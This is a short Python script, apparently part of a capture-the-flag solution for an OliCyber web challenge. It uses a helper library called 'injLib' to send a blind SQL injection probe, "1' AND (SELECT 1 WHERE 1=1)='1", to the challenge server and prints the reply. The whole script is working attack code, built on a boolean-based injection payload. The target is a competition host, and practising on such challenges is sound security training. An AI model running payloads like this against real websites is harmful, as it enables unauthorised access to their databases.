import injLib

inj = injLib.Inj('http://web-17.challs.olicyber.it')
response, error = inj.blind("1' AND (SELECT 1 WHERE 1=1)='1")
print(response)